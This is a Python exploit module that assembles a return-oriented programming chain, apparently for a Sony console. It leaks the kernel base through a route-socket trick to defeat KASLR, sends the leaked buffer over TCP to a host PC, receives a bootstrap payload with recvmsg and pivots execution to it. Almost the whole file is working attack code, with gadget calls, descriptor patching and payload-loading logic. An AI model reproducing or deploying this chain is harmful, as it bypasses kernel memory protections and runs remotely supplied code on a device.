"""KASLR leak: route socket trick to leak kernel base, then load payload."""
import struct
from rop import *


def build_kaslr_leak(N, LC, LK_base, base, conn_fd_addr, payload_dest, settle_us=0):
    """KASLR leak → send leak to PC → read payload → pivot to it.

    conn_fd_addr: where the exploit stored the TCP conn_fd.
    payload_dest: where to read the 0x1000-byte padded bootstrap (BUF+0x40000).
    Uses memcpy to load conn_fd into write/read fd slots.
    Shares the RTM write/read buffer to save space.
    Must fit in 1280 bytes.
    """
    r = Rop(N, LC, LK_base, base)

    # Optional settle window before opening the route socket (off by default)
    if settle_us:
        r.sleep(settle_us)

    # ── Route socket via raw LK_SOCKET syscall ──
    # LK_SOCKET(domain, type, proto) — 3 args only, no Sony wrapper
    r.set_args(AF_ROUTE, SOCK_RAW, 0)
    r.call_lk('socket')

    s_w = r.store_slot()
    s_r = r.store_slot()

    # write(route_fd, rtm_buf, 0x1EF)
    t_w = r.target()
    r.pop_rdi(0)
    r.pop_rdx(0x1EF)
    rsi_w = r.pos() + 8
    r.pop_rsi(0)
    r.call_lk('write')

    # usleep(200ms with settle, 100ms default) — let kernel process the lookup
    r.sleep(200000 if settle_us else 100000)

    # read(route_fd, rtm_buf, 0x1EF) — same buffer
    t_r = r.target()
    r.pop_rdi(0)
    r.pop_rdx(0x1EF)
    rsi_r = r.pos() + 8
    r.pop_rsi(0)
    r.call_lk('read')

    r.link(s_w, t_w); r.link(s_r, t_r)

    # sendnotif("KASLR OK") — disabled: dispatcher state varies per boot
    # and it crashed the chain before the memcpy steps on some boots.
    # notif1 = r.pos() + 8
    # r.pop_rdi(0)
    # r.call_n(N_SENDNOTIF)

    # ── memcpy conn_fd → tcp_write fd slot ──
    r.nop()  # align memcpy to even index
    mcpy1_dst = r.pos() + 8
    r.set_args(0, conn_fd_addr, 8)
    r.call_n(N_PLT_MEMCPY)

    # ── memcpy conn_fd → tcp_read fd slot ──
    r.nop()
    mcpy2_dst = r.pos() + 8
    r.set_args(0, conn_fd_addr, 8)
    r.call_n(N_PLT_MEMCPY)

    # ── write(conn_fd, rtm_buf, 0x1EF) → send full leak buffer to PC ──
    tcp_w_fd = r.target()
    r.pop_rdi(0)              # fd (patched by memcpy1)
    r.pop_rdx(0x1EF)
    rsi_send = r.pos() + 8
    r.pop_rsi(0)              # → rtm_buf (leaked data)
    r.call_lk('write')

    # ── recvmsg(conn_fd, msghdr, MSG_WAITALL) → bootstrap at payload_dest ──
    # Uses a 3-argument raw recvmsg (no stale R8/R9) and a host-padded
    # 0x1000-byte prebuilt msghdr/iovec stored inside this chain's data
    # section (unlike outer-packet bytes, chain data survives to the call).
    r.pop_rax(0x1B)  # SYS_RECVMSG
    tcp_r_fd = r.target()
    args_start = r.pos()
    r.set_args(0, 0x1111111111111111, 0x40)  # msg placeholder, MSG_WAITALL
    msg_slot = None
    for off in range(args_start, r.pos(), 8):
        if struct.unpack_from('<Q', r.buf, off)[0] == 0x1111111111111111:
            msg_slot = off
            break
    if msg_slot is None:
        raise RuntimeError('recvmsg msghdr placeholder not found')
    r.qw(r._lk('clean_syscall'))

    # pivot to payload
    pivot_base = r.pos() + 8
    r.pop_rdi(0)
    r.pivot()

    # ── Patch memcpy destinations ──
    r.set(mcpy1_dst, r.addr(tcp_w_fd))
    r.set(mcpy2_dst, r.addr(tcp_r_fd))

    # ── Data section ──
    rtm_off = r.place(build_rtm_get())
    # Bootstrap receive size fixed at 0x1000; host pads payload to it.
    iov = struct.pack('<QQ', payload_dest, 0x1000)
    iov_off = r.place(iov)
    msg = bytearray(0x30)
    struct.pack_into('<Q', msg, 0x10, r.addr(iov_off))  # msg_iov
    struct.pack_into('<I', msg, 0x18, 1)                # msg_iovlen
    msg_off = r.place(bytes(msg))
    r.set(msg_slot, r.addr(msg_off))

    # Patch data references
    r.set(rsi_w, r.addr(rtm_off))
    r.set(rsi_r, r.addr(rtm_off))
    r.set(rsi_send, r.addr(rtm_off))
    # r.set(notif1, r.addr(msg1_off))  # sendnotif disabled
    r.set(pivot_base, payload_dest)

    return r.build(auto_ending=False)  # pivots to payload chain
